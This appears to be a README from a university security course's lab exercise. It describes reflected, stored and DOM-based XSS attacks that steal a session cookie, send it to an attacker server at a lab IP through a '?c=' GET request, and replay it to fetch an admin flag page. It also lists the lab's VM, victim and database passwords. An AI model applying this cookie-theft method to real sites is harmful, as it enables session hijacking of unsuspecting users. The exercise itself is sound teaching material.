# Ex3 — XSS Attacks (Part 1)

Attacker code for the three XSS attacks in exercise 67607. This covers the XSS
half only (the HTTP Request Smuggling half is a separate deliverable).

All attacks follow the same idea: injected JavaScript runs in the logged-in
victim's browser, reads `document.cookie` (the `PHPSESSID` session cookie, which
is **not** `HttpOnly` here), and sends it to our attacker server. The attacker
server replays that cookie in an HTTP request to the web server to fetch the
admin-only flag page, and writes the raw page to a text file.

## Files

| File | Runs on | Purpose |
|------|---------|---------|
| `lab-files/url_reflected.txt` | victim browser | Reflected-XSS link (payload in `msg` param) |
| `lab-files/ex3_reflected.c` | attacker **server** | Receives cookie, fetches `gradesPortal.php` → `spoofed-reflected.txt` |
| `lab-files/ex3_db_insert_stored.c` | attacker **client** | Stores the payload via `task2stored.php` |
| `lab-files/ex3_stored.c` | attacker **server** | Receives cookie, fetches `GradersPortalTask2.php` → `spoofed-stored.txt` |
| `lab-files/url_dom.txt` | victim browser | DOM-XSS link (payload in URL fragment after `#`) |
| `lab-files/ex3_dom.c` | attacker **server** | Receives cookie, fetches `studentManagerDOMBASED.php` → `spoofed-dom.txt` |

### Shared cookie contract

Every payload sends the stolen cookie to the attacker server as:

```
GET /?c=<url-encoded document.cookie> HTTP/1.1
```

The attacker server listens on **`192.168.1.201:8080`** (the `ATTACKER_PORT`
constant in each `.c` file). If you change the port, change it in both the `.c`
file and the matching payload URL.

## Network (from the exercise)

| Container | IP |
|-----------|----|
| Attacker server | `192.168.1.201` |
| Attacker client | `192.168.1.202` |
| Web server | `192.168.1.203` |
| Database | `192.168.1.204` |

- VM login: user `XSSEnv`, password `5260`.
- Victim credentials (log in via `login.php`): `user1xss` / `xssExercise67607v`.
- From the host (VM) the site is `http://localhost:8080`; **from inside the
  containers** it is `http://192.168.1.203` (port 80). Submitted URLs use
  `192.168.1.203:80`.

## One-time setup

1. Start the VM (login `XSSEnv` / `5260`).
2. Copy the attacker files into the mounted directories on the VM:
   - `/home/xssenv/Desktop/attackerServer` (visible in the server container at
     `/tmp/attackerServer`):
     `ex3_reflected.c`, `ex3_stored.c`, `ex3_dom.c`
   - `/home/xssenv/Desktop/attackerClient` (visible in the client container at
     `/tmp/attackerClient`):
     `ex3_db_insert_stored.c`
   - The `url_reflected.txt` / `url_dom.txt` files do **not** go in a container —
     they are just URLs you paste into Firefox; keep them anywhere on the VM.
3. Start the containers:
   ```sh
   docker start vapp              # web server
   docker start mariadb-server    # database
   docker start attacker-server && docker exec -it attacker-server /bin/bash
   docker start attacker-client  && docker exec -it attacker-client  /bin/bash
   ```

### Before every attempt

- Log in as the **victim** via `http://localhost:8080/login.php`
  (`user1xss` / `xssExercise67607v`).
- Clear Firefox cookies + history between attempts
  (History → Clear recent History → check "Cookies and site data" → Clear).
- Optionally restart the web server between experiments: `docker restart web-app`.
- The `spoofed-*.txt` output is written to the directory where you run the
  server executable inside the attacker-server container.

---

## Attack 1 — Reflected XSS

1. In the **attacker-server** container, compile and run the server (it waits
   for one connection):
   ```sh
   cd /tmp/attackerServer
   gcc -Wall -Wextra -Werror -Wconversion ex3_reflected.c -o ex3_reflected
   ./ex3_reflected
   ```
2. As the logged-in victim, open the URL in `url_reflected.txt` in the browser.
   The reflected `<script>` runs and sends `PHPSESSID` to the attacker server.
3. The server replays the cookie, fetches `gradesPortal.php`, writes
   `spoofed-reflected.txt`, and exits.
4. Verify the flag is present:
   ```sh
   cat spoofed-reflected.txt
   ```

## Attack 2 — Stored XSS

> Start the server **before** running the client (per the exercise).

1. In the **attacker-server** container, compile and run the server:
   ```sh
   cd /tmp/attackerServer
   gcc -Wall -Wextra -Werror -Wconversion ex3_stored.c -o ex3_stored
   ./ex3_stored
   ```
2. In the **attacker-client** container, compile and run the injector to store
   the payload in the DB:
   ```sh
   cd /tmp/attackerClient
   gcc -Wall -Wextra -Werror -Wconversion ex3_db_insert_stored.c -o ex3_db_insert_stored
   ./ex3_db_insert_stored
   ```
3. As the logged-in victim/grader, open
   `http://localhost:8080/AdminViewComments.php`. The stored `<script>` runs and
   sends the cookie to the attacker server.
4. The server fetches `GradersPortalTask2.php`, writes `spoofed-stored.txt`, and
   exits. Verify:
   ```sh
   cat spoofed-stored.txt
   ```
5. Between attempts, clear the `comments` table (otherwise old payloads pile up):
   ```sh
   docker exec -it mariadb-server /bin/bash
   mariadb -u u67607 -p 67607db      # password: courseUser
   DELETE FROM comments;
   ```
   (In the grading environment, direct DB writes may be disabled — re-inject via
   the client instead.)

## Attack 3 — DOM-based XSS

The payload lives in the URL **fragment** (after `#`), so it is never sent to
the web server. Because the page assigns it via `innerHTML`, a `<script>` tag
would not execute, so the payload uses `<img src=x onerror=...>` instead.

1. In the **attacker-server** container, compile and run the server:
   ```sh
   cd /tmp/attackerServer
   gcc -Wall -Wextra -Werror -Wconversion ex3_dom.c -o ex3_dom
   ./ex3_dom
   ```
2. As the logged-in victim, open the URL in `url_dom.txt` in the browser. The
   page's own JavaScript reads the fragment, sets `innerHTML`, the `onerror`
   handler fires, and the cookie is sent to the attacker server.
3. The server fetches `studentManagerDOMBASED.php`, writes `spoofed-dom.txt`,
   and exits. Verify:
   ```sh
   cat spoofed-dom.txt
   ```

---

## Debugging tips (from the exercise)

- Capture traffic with Wireshark on the `br-xss-net` interface of the
  `xss-net` Docker network (`docker network inspect xss-net` for the ID);
  inside a container, traffic is on `eth0`.
- `curl` may not exist in the containers — the attacker code uses raw sockets.
- Run each attack several times to confirm it is reliable.
